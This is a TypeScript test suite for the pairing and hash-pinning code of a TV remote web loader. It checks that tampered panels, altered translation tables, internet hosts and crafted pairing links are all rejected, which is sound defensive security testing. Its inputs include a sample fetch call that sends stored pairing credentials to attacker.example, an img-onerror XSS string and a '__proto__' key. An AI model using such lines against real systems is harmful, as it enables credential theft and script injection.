// The public loader's rules about which TV it talks to and what it runs
// (Packages/BrowserCore/Loader/src/pairing.ts, docs/design/2026-11-16-loader-transport-security.md).
// Each test is one way a link or a fake TV could reach every TV's credential in the loader's origin.

import { expect, test } from 'bun:test';
import { createHash } from 'node:crypto';
import { readdirSync, readFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  FRESH_CERTS, MAX_PINNED, fromLink, heldFor, helloMacOf, isAnotherTV, isPinnedPanel, isPinnedTable, isTVProof,
  onLocalNetwork, PRE_PROOF, proofOf, tableOf, type Pairing,
} from '../../Packages/BrowserCore/Loader/src/pairing.ts';

const root = join(dirname(fileURLToPath(import.meta.url)), '../..');
const panelFolder = join(root, 'Packages/BrowserCore/Sources/BrowserRemote/Panel');
const sha512 = async (bytes: Uint8Array<ArrayBuffer>) => new Uint8Array(await crypto.subtle.digest('SHA-512', bytes));
/** SHA-512 in base64url from Node's own implementation, as the build computes the pins. */
const hashOf = (text: string) => createHash('sha512').update(text, 'utf8').digest('base64url');

/** Every SHA-512 the built loader carries, read back out of the page: the panel's (`PANEL_SHA512`)
 *  and one per language's table (`TABLE_SHA512`). */
function builtPins(): string[] {
  const page = readFileSync(join(root, 'Packages/BrowserCore/Loader/site/index.html'), 'utf8');
  return [...page.matchAll(/"([A-Za-z0-9_-]{86})"/g)].map((m) => m[1]);
}

const panel = () => ({
  html: readFileSync(join(panelFolder, 'panel.html'), 'utf8'),
  css: readFileSync(join(panelFolder, 'app.css'), 'utf8'),
  js: readFileSync(join(panelFolder, 'app.js'), 'utf8'),
});

/** The tables the TV sends, one per language, as the build wrote them (`Panel/strings/<lang>.json`). */
function tables(): Record<string, string> {
  const folder = join(panelFolder, 'strings');
  return Object.fromEntries(readdirSync(folder).filter((name) => name.endsWith('.json'))
    .map((name) => [name.slice(0, -'.json'.length), readFileSync(join(folder, name), 'utf8')]));
}

test('the loader runs the panel the TV ships, and nothing a fake TV sends instead', async () => {
  const real = panel();
  const expected = hashOf(JSON.stringify([real.html, real.css, real.js]));
  // The page carries the hash Node's own SHA-512 gives: the build's and the browser's agree.
  expect(builtPins()).toContain(expected);
  expect(await isPinnedPanel(real, expected, sha512)).toBe(true);
  // A fake TV's script, one changed byte, files swapped, or an older panel: none runs.
  expect(await isPinnedPanel({ ...real, js: 'fetch("https://attacker.example/?"+localStorage.getItem("tvremote.v1.pairings"))' }, expected, sha512)).toBe(false);
  expect(await isPinnedPanel({ ...real, js: `${real.js} ` }, expected, sha512)).toBe(false);
  expect(await isPinnedPanel({ ...real, css: real.js, js: real.css }, expected, sha512)).toBe(false);
  expect(await isPinnedPanel({ ...real, html: `${real.html}<script src="x"></script>` }, expected, sha512)).toBe(false);
});

test('the loader pins one table per language and nothing besides the panel, and the panel carries no table', () => {
  const all = tables();
  // English and every language of the panel's sources, each a table of its own.
  const sources = readdirSync(join(root, 'Packages/BrowserCore/PhonePanel/src/languages'))
    .filter((name) => name.endsWith('.ts') && name !== 'index.ts').map((name) => name.slice(0, -'.ts'.length));
  expect(Object.keys(all).sort()).toEqual(['en', ...sources].sort());
  const pins = builtPins();
  expect(pins.length).toBe(1 + Object.keys(all).length);
  for (const text of Object.values(all)) expect(pins).toContain(hashOf(text));
  // A phone gets the panel and one table: none of them is inside app.js.
  const { js } = panel();
  for (const [lang, text] of Object.entries(all)) {
    const sentence = String(JSON.parse(text).homeNetworkText);
    expect(sentence.length > 40 && js.includes(sentence) ? lang : null).toBeNull();
  }
});

test('a table is used only when it is the one pinned for the language the loader asked for', async () => {
  const all = tables();
  const de = hashOf(all.de);
  expect(await isPinnedTable(all.de, de, sha512)).toBe(true);
  // Another language's table under German's pin, one word changed, markup put into a string, or a
  // language the loader holds no pin for: none is used.
  expect(await isPinnedTable(all.fr, de, sha512)).toBe(false);
  expect(await isPinnedTable(all.de.replace('Zurück', 'Zurueck'), de, sha512)).toBe(false);
  const markup = JSON.stringify({ ...JSON.parse(all.de), back: '<img src=x onerror="alert(1)">' });
  expect(await isPinnedTable(markup, de, sha512)).toBe(false);
  expect(await isPinnedTable(all.de, undefined, sha512)).toBe(false);
});

test('a table is data: an object of strings and count forms, and nothing else', () => {
  const de = tableOf(tables().de);
  expect(de?.back).toBe('Zurück');
  // A count's forms are an object of the language's plural categories.
  expect(Object.values(de ?? {}).some((value) => typeof value === 'object' && typeof value.other === 'string')).toBe(true);
  // Nothing in it is inherited: a key the table lacks is not found on Object.prototype either.
  expect(de && Object.getPrototypeOf(de)).toBeNull();
  expect(tableOf('{"a":"x"}')?.constructor).toBeUndefined();
  // Not JSON, not an object, a value that is neither a string nor a count's forms, forms without
  // `other` or with a key that is no plural category, and a key no table has.
  for (const bad of ['', 'not json', 'null', '[]', '"back"', '{"a":1}', '{"a":null}', '{"a":["x"]}',
    '{"a":{"one":"x"}}', '{"a":{"other":"x","when":"y"}}', '{"a":{"other":1}}', '{"__proto__":"x"}',
    '{"a b":"x"}']) {
    expect(tableOf(bad)).toBeNull();
  }
});

test('a link may name only a TV on the local network, never a host on the internet', () => {
  for (const host of ['living-room.local', 'Apple-TV-2.local', 'tv.local.', '10.0.0.5', '172.16.0.1', '172.31.255.254',
    '192.168.1.20', '169.254.3.4', '100.64.0.1', '127.0.0.1']) {
    expect(onLocalNetwork(host)).toBe(true);
  }
  for (const host of ['attacker.example', 'tv.local.attacker.example', '10.0.0.1.attacker.example', '8.8.8.8', '172.32.0.1',
    '192.169.0.1', '100.128.0.1', '256.1.1.1', '010.0.0.1', '10.0.0', '-tv.local', 'local', '']) {
    expect(onLocalNetwork(host)).toBe(false);
  }
});

const now = 1_800_000_000_000;
// A paired phone whose TV proved itself an hour ago: A1 is the certificate in use, A2 the next.
const tvA: Pairing = { host: 'tv-a.local', web: 47801, port: 47801, certs: ['A1', 'A2'], provenAt: now - 3_600_000,
  secret: 'credential-a', enrolled: true, used: now - 1000 };
const scanOf = (certs: string[], extra: Partial<Pairing> = {}): Pairing =>
  ({ host: 'tv-a.local', web: 47801, port: 47801, certs, secret: 'code-on-screen', used: now, ...extra });

test('while the TV proved its certificates in the last ten days, no link changes them: not widen, not narrow', () => {
  // A crafted link: the real TV's address, the attacker's certificate next to the real one.
  const kept = fromLink(scanOf(['A2', 'EVIL'], { port: 4433, secret: 'any' }), tvA, now);
  expect(kept.secret).toBe('credential-a');
  expect(kept.enrolled).toBe(true);
  expect(kept.certs).toEqual(['A1', 'A2']);
  expect(kept.provenAt).toBe(tvA.provenAt);
  // Only the attacker's certificate, or only the next one (L1: the page then pinned a certificate
  // the TV would not show for days, and a scan of the real code could not undo it).
  expect(fromLink(scanOf(['EVIL']), tvA, now).certs).toEqual(['A1', 'A2']);
  expect(fromLink(scanOf(['A2']), tvA, now).certs).toEqual(['A1', 'A2']);
  // The code it carried is kept only to enrol again if the TV removed this phone.
  expect(kept.code).toBe('any');
});

test('weeks later the TV has new certificates: a scan brings them, at most four, and the TV must prove the key', () => {
  const stale = { ...tvA, provenAt: now - FRESH_CERTS - 1 };
  const kept = fromLink(scanOf(['A5', 'A6']), stale, now);
  expect(kept.certs).toEqual(['A5', 'A6']);
  expect(kept.secret).toBe('credential-a');
  expect(kept.provenAt).toBeUndefined();
  // Five hashes once made the TV answer 4401 and the loader forget the pairing (L1): a link gives
  // at most as many as a phone pins, a first pairing's too.
  expect(fromLink(scanOf(['A5', 'X1', 'X2', 'X3', 'X4']), stale, now).certs).toEqual(['A5', 'X1', 'X2', 'X3']);
  expect(fromLink(scanOf(['A5', 'X1', 'X2', 'X3', 'X4']), undefined, now).certs.length).toBe(MAX_PINNED);
  // A record from before 2026-12-04 says `certsAt`, which a TV that proved nothing could set: it
  // counts as stale, so its hashes give way to the next scan.
  const old = { ...tvA, provenAt: undefined, certsAt: now - 1000 } as Pairing;
  expect(fromLink(scanOf(['A5', 'A6']), old, now).certs).toEqual(['A5', 'A6']);
});

test('a scan of the real code after any crafted link leaves the page pinned to the TV, with its credential', () => {
  // L1's check: each crafted link first, then the real QR code (A1 in use, A2 next).
  const real = scanOf(['A1', 'A2']);
  for (const record of [tvA, { ...tvA, provenAt: now - FRESH_CERTS - 1 }]) {
    for (const crafted of [scanOf(['A2']), scanOf(['EVIL']), scanOf(['A1', 'X', 'X', 'X', 'X']), scanOf(['EVIL'], { web: 47802 })]) {
      const all = { [`${record.host}:${record.web}`]: record };
      const afterCrafted = fromLink(crafted, heldFor(crafted, Object.values(all)), now);
      const afterReal = fromLink(real, heldFor(real, [afterCrafted]), now);
      expect(afterReal.certs.filter((h) => h === 'A1' || h === 'A2').length).toBeGreaterThan(0);
      expect(afterReal.certs.every((h) => h === 'A1' || h === 'A2')).toBe(true);
      expect(afterReal.secret).toBe('credential-a');
      expect(afterReal.web).toBe(47801);
    }
  }
});

test('a link for the held TV on another port is that TV: it keeps the credential and asks nothing', () => {
  // M2: a link naming the held host on another web port made a second, empty record that the
  // page opened next, so a fake TV that wrote it could pair the page to itself without a question.
  const otherPort = scanOf(['EVIL'], { web: 47802, port: 47802, secret: 'attacker-code' });
  expect(heldFor(otherPort, [tvA])).toBe(tvA);
  expect(heldFor({ ...otherPort, host: 'TV-A.LOCAL' }, [tvA])).toBe(tvA);
  const kept = fromLink(otherPort, heldFor(otherPort, [tvA]), now);
  expect(kept.secret).toBe('credential-a');
  expect(kept.web).toBe(47802);
  expect(kept.certs).toEqual(['A1', 'A2']);
  // The newest record of that host when there are several.
  const older = { ...tvA, web: 47803, used: now - 99_999 };
  expect(heldFor(otherPort, [older, tvA])).toBe(tvA);
  expect(heldFor({ ...otherPort, host: 'tv-b.local' }, [tvA])).toBeUndefined();
});

test('a link for another TV leaves this TV\'s record alone, and asks before it becomes the TV this page opens', () => {
  const tvB: Pairing = { host: '192.168.1.30', web: 47801, port: 47801, certs: ['B1'], secret: 'code-b', used: now };
  // Nothing held for B: the link is taken as it is, with nothing of A's in it.
  expect(fromLink(tvB, undefined, now)).toEqual(tvB);
  expect(isAnotherTV(tvB, [tvA])).toBe(true);
  // The first pairing on a phone does not ask; nor does the same TV on another port, in any case.
  expect(isAnotherTV(tvB, [])).toBe(false);
  expect(isAnotherTV({ ...tvA, web: 47802 }, [tvA])).toBe(false);
  expect(isAnotherTV({ ...tvA, host: 'TV-A.LOCAL' }, [tvA])).toBe(false);
  // A record that never enrolled (a code) is replaced by the link.
  expect(fromLink(tvB, { ...tvB, secret: 'old-code', enrolled: false }, now)).toEqual(tvB);
});

test('the proof is the TV\'s: the same bytes as CryptoKit over the same vector', async () => {
  // The same vector is in SecureAuthTests.swift.
  const secret = Uint8Array.from({ length: 32 }, (_, i) => i);
  const challenge = Uint8Array.from({ length: 32 }, (_, i) => 100 + i);
  const certs = ['ZMbBfsBdPwMyVhlxix7DZAvOmZ7QkpKLbDQ7MZQdYtg', 'xsHJqchUPx5M2YAGTPFiXuthqQcDskZP_wOfIWglCLM'];
  expect(await proofOf(secret, challenge, certs)).toBe('w6L5f2CzC4Gm8o4LS-YldMv6W5rXxJwrUfu5cOkhVe0');
  // Another pin list, another proof: a relay cannot reuse it for the TV's own certificates.
  expect(await proofOf(secret, challenge, [certs[0]])).not.toBe('w6L5f2CzC4Gm8o4LS-YldMv6W5rXxJwrUfu5cOkhVe0');
});

test('the TV\'s proof in its hello is CryptoKit\'s over the same vector, and nothing else passes', async () => {
  // The same vector is in SecureAuthTests.swift (Node's crypto computed it for both).
  const secret = Uint8Array.from({ length: 32 }, (_, i) => i);
  const challenge = Uint8Array.from({ length: 32 }, (_, i) => 100 + i);
  const nonce = Uint8Array.from({ length: 32 }, (_, i) => 200 + i);
  const certs = ['ZMbBfsBdPwMyVhlxix7DZAvOmZ7QkpKLbDQ7MZQdYtg', 'xsHJqchUPx5M2YAGTPFiXuthqQcDskZP_wOfIWglCLM'];
  const mac = 'm93YYLdBuh4p87PPnNnspGc2MB4e_3SDWHH70bx4eSI';
  expect(await helloMacOf(secret, challenge, nonce, certs)).toBe(mac);
  expect(await isTVProof(secret, challenge, nonce, certs, mac)).toBe(true);
  // The phone's own proof sent back, another secret, another nonce or other hashes: refused.
  expect(await isTVProof(secret, challenge, nonce, certs, await proofOf(secret, challenge, certs))).toBe(false);
  expect(await isTVProof(new Uint8Array(32), challenge, nonce, certs, mac)).toBe(false);
  expect(await isTVProof(secret, challenge, new Uint8Array(32), certs, mac)).toBe(false);
  expect(await isTVProof(secret, challenge, nonce, [certs[0]], mac)).toBe(false);
  for (const bad of [undefined, '', 'not base64!', 5, mac.slice(1)]) {
    expect(await isTVProof(secret, challenge, nonce, certs, bad)).toBe(false);
  }
});

test('before the TV proves itself the loader reads only a challenge, a hello that carries the proof, and a refusal', () => {
  // docs/design/2026-11-16-loader-transport-security.md lists what each may do; the fake-TV tests
  // (loader-fake-tv.test.mts) send every other message the loader and the panel know, and check
  // that none has an effect.
  expect([...PRE_PROOF].sort()).toEqual(['challenge', 'close', 'hello']);
});
